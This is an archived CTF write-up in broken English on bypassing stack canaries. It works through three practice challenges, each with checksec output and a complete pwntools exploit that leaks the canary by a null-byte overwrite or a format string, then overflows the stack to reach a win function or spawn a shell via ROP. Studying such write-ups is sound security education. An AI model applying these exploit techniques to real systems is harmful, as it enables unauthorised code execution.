---
title: pwn bypass
author: ctf
blog_name: 书鱼
blog_url: https://ctf.org.cn/
source_url: https://ctf.org.cn/2022/10/25/%E4%B9%8B%E5%89%8D%E7%9A%84/pwn-bypass
published_at: '2022-10-25'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags: []
summary: This article will record some poc for pwn bypass. canary like a cookie on the ebp with random bytes after function
  call retn ,system will check canary has been...
license: 版权归原作者所有
content_hash: sha256:dafac6d662ace9ed0cd14b4f715165c1d0edd6010b6102f96bd33e2bc673c22f
---

> **原文标题**：pwn bypass
> **作者 / 博客**：ctf（[书鱼](https://ctf.org.cn/)）
> **原文链接**：<https://ctf.org.cn/2022/10/25/%E4%B9%8B%E5%89%8D%E7%9A%84/pwn-bypass>
> **发布日期**：2022-10-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

This article will record some poc for pwn bypass.

## 1、Canary

canary like a cookie on the ebp with random bytes

```
       +-----------------+
       |     retaddr     |
       +-----------------+
       |     saved ebp   |
ebp--->+-----------------+
       |     canary      |
       +-----------------+
       |                 |
       |                 |
       |                 |
       |                 |
       |                 |
       |                 |
esp--->+-----------------+
```

after function call retn ,system will check canary has been modified,it look likes cookie.
so if we want stack overflow ,we should record canary .

### 1.1、OverWrite 0x00

canary ends with 0x00 in case of read by function “printf” or “read”,so we can over write 0x00 to leak canary

#### Q1、Shanghai Medical CTF pwn

[attachment](shyl_pwn "shyl_pwn")

```
checksec pwn
Arch:     amd64-64-little
RELRO:    Partial RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
```

![](./images/01.webp)

in function format we can record canary,then use function overflow to stackoverflow

exp:

```python
from pwn import *

sh=remote("./pwn")
payload1=b"a"*0x109
sh.recvuntil("enter:\n")
sh.send("2\n")
sh.recvuntil("input: \n")
sh.send(payload1)
canary=u64(b"\x00"+sh.recv()[0x109:0x110])
print(hex(canary))

sh.send("1\n")
sh.recvuntil("input: \n")
succ_addr=0x0000000000401320
payload2=b"a"*0x108+p64(canary)+p64(0)+p64(succ_addr)
sh.send(payload2)
sh.recvuntil("enter:\n")
sh.send("2333\n")
sh.interactive()
```

#### Q2、bugku canary

[attachment](bugkucanary "bugkucanary")

```
checksec bugkucanary
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

![](./images/02.webp)

exp

```python
from pwn import *
#context.terminal=['gnome-terminal','-x','sh','-c']
context.log_level='debug'
sh=process("./bugkucanary")
#pwnlib.gdb.attach(sh,'b *0x00000000004008E0')
sh.recv()
sh.sendline(b'a'*(0x240-8))
#sh.send(b'a'*(0x240-8+1))
sh.recvuntil(b'a'*(0x240-8)+b"\n")
canary=b'\x00'+sh.recv()[0:7]
print(hex(u64(canary)))

call_system=0x000000000040080C
bin_sh=0x0000000000601068
pop_rdi=0x0000000000400963

payload=b"a"*(0x210-0x8)+canary+b"a"*8+p64(pop_rdi)+p64(bin_sh)+p64(call_system)
sh.send(payload)
sh.recv()
sh.interactive()
```

### 1.2、Fmt

some times we can use %pad$p to read canary

#### Q1、Adworld_Mary_Morton

[attachment](Adworld_Mary_Morton "Adworld_Mary_Morton")

```
checksec Adworld_Mary_Morton

    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

in choice two,is has a fmt hole,and canary position is (0x90-0x8)/8+6

![](./images/03.webp)

and choice one has a stackoverflow hole

![](./images/04.webp)

so first we use fmt to leak canary ,than use stackoverflow to getshell.
by the way ,the overflow size can just only 0x100-0x90,but a backdoor function is given

![](./images/05.webp)

exp

```python
from pwn import *
context.log_level="debug"
#context.terminal=['gnome-terminal','-x','sh','-c']
sh=process("./Adworld_Mary_Morton")
#pwnlib.gdb.attach(sh,'b *0x0000000000400944')

sh.recv()
sh.sendline("2")
sh.sendline("%23$p")
canary=sh.recvuntil("00")
print(canary)
canary=int(canary,16)

success_addr=0x00000000004008DE

payload=b"a"*(0x90-8)+p64(canary)+b"a"*8+p64(success_addr)

sh.recv()
sh.sendline("1")
sh.sendline(payload)
print(sh.recv())
sh.interactive()
```
